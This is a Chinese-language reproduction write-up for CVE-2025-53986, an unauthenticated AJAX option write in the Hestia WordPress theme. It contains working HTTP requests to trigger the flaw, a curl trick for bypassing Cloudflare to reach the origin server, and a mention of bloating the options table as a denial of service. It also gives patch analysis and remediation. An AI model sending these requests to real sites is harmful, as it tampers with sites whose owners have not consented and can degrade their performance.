# CVE-2025-53986：Hestia/Hestia Pro dismissed_notice_handler 未授权 AJAX 写 WordPress 选项

## 前置条件
- 目标 WordPress 站点启用主题 Hestia 或 Hestia Pro，版本 <= 3.2.10（3.2.11 修复）。
- **无需任何账号或 Cookie**：handler 以 `wp_ajax_nopriv_` 注册，匿名即可调用；低权订阅者（subscriber）同样有效。
- 版本指纹：`GET /wp-content/themes/hestia-pro/style.css`（免费版为 `/wp-content/themes/hestia/`），文件头含 `Version:` 字段。
- 前端形态确认：同级 `assets/js/admin/customizer-notices-handler.js`，其请求 data 仅含 `action`/`control`、**无 nonce 字段**，即为未修复形态。

## 漏洞点（源码）
`inc/customizer/class-hestia-customizer-notices.php`：
```php
add_action( 'wp_ajax_nopriv_dismissed_notice_handler', array( $this, 'dismissed_notice_handler' ) );
// handler 内：
$control_id = sanitize_text_field( wp_unslash( $_POST['control'] ) );
update_option( 'dismissed-' . $control_id, true );
die();
```
无 `check_ajax_referer`/`wp_verify_nonce`、无 `current_user_can('manage_options')`。

## 复现步骤与判据
1) **版本指纹**
```
GET /wp-content/themes/hestia-pro/style.css HTTP/1.1
Host: <target>
```
判据：HTTP 200 且文件头 `Version:` 落在 <= 3.2.10。

2) **匿名触发**
```
POST /wp-admin/admin-ajax.php HTTP/1.1
Host: <target>
Content-Type: application/x-www-form-urlencoded

action=dismissed_notice_handler&control=<任意名>
```
判据：HTTP 200，响应体恒为 7 字节 `EF BB BF 20 20 20 20`（BOM+空格，handler 正常 `die()` 出口）。此即 `update_option('dismissed-<任意名>', true)` 已执行的信号（零数据回显）。

3) **阴性对照（必做，排除 WAF/统一拦截伪造 200）**
```
POST /wp-admin/admin-ajax.php
action=dismissed_notice_handler_zzq
```
判据：HTTP 400，body `"0"`（WP 对未注册 action 的标准响应）。若此对照也回 200，说明有统一拦截层，第 2 步的 200 不可信。

4) **机理对照（区分"无校验"与"有 nonce 但没带"）**
```
POST /wp-admin/admin-ajax.php
action=hestia_wizard_step_process
（或 action=hestia_set_logo_and_icon）
```
判据：均 HTTP 403，body `"-1"`（同主题其它 nopriv handler 有 `check_ajax_referer`）。唯独 `dismissed_notice_handler` 无任何校验，这正是漏洞点。

5) **低权登录用户旁证（可选）**
带 subscriber Cookie、伪造 `nonce=任意值` 重发第 2 步请求：仍 HTTP 200 / 7 字节，nonce 参数被完全忽略，证明 handler 不校验 nonce 也不校验 capability。

6) **与 Cloudflare 共存时的口径**
站点前置 Cloudflare 时可用 `curl --resolve <host>:443:<源站IP>` 绕过 CDN 直连源站复核；判定标准与走 CDN 完全一致（200 / 7 字节 + 双对照）。

7) **补丁验证（本地 diff 官方包）**
从 downloads.wordpress.org 取 `hestia.3.2.10.zip` 与 `hestia.3.2.11.zip`，`diff -ru` 后：3.2.11 唯一安全修复即删除 `wp_ajax_nopriv_dismissed_notice_handler` 注册，handler 头部新增 `wp_verify_nonce($_POST['nonce'],'hestia-customizer_notices_nonce')` 与 `current_user_can('manage_options')`，JS 补 nonce 字段。与 Patchstack CVE-2025-53986（unauthenticated，CVSS 5.3，3.2.11 patched）一致。

## 效果与边界（重要：别高估）
| 能力 | 判定 |
|---|---|
| 未授权写 `dismissed-<control>` 前缀 option，值恒 `true`（存库标量 `'1'`） | ✅ 唯一效果 |
| 隐藏主题后台通知 | ✅ |
| 唯一名批量制造 autoload 选项膨胀（wp_options 性能 DoS） | ⚠️ 技术可行，属完整性破坏，非数据/权限目标 |
| 任意 option 写 | ❌ 前缀与值硬编码 |
| 读取数据/拖库 | ❌ handler 直接 `die()`，零回显，WP 侧无对应回读接口 |
| RCE / 提权 / 文件写 / WebShell | ❌ 写入标量 `'1'` 无任何触发面 |

补充（2026-11-07 逐项排除）：`control` 经 `sanitize_text_field` 处理、`update_option` 内部走 `$wpdb->prepare`，不存在 SQLi 也无法突破 `dismissed-` 前缀；WordPress 核心与站点已知插件/主题均不消费 `dismissed-*` 选项，无二次注入或反序列化分支；选项写入不改变角色/能力/用户表，不产生认证态。

## 失败常见原因
- 主题已升级 >=3.2.11：匿名请求同未注册 action 一样回 400 `"0"`；登录用户回 403 `"-1"` 或 "Invalid nonce." —— 这本身就是已修复的判据。
- 免费版目录为 `hestia` 而非 `hestia-pro`，style.css 与 JS 路径相应调整。
- CDN/WAF 对 admin-ajax 统一返回 200：必须做第 3 步阴性对照排除假阳性。
- 响应不是 7 字节 BOM+空格：可能是主题组合输出差异，以「200 且与未注册 action/其它 nonce handler 的 400/403 形成对照差」为准。

## 修复建议
1. 升级 Hestia/Hestia Pro >= 3.2.11。
2. 短期无法升级时，在 WAF/反代层拦截匿名 `action=dismissed_notice_handler` 的 admin-ajax 请求。
3. 清理数据库中异常 `dismissed-*` autoload 选项并监控 wp_options autoload 规模。

## 证伪条件（本条判断失效情形）
1) 任一插件/主题按 `dismissed-*` 选项值触发反序列化/文件操作/代码执行；或
2) 出现可回读 option 的信道，使"写后读"成为数据回传通道。
届时应重启利用评估。
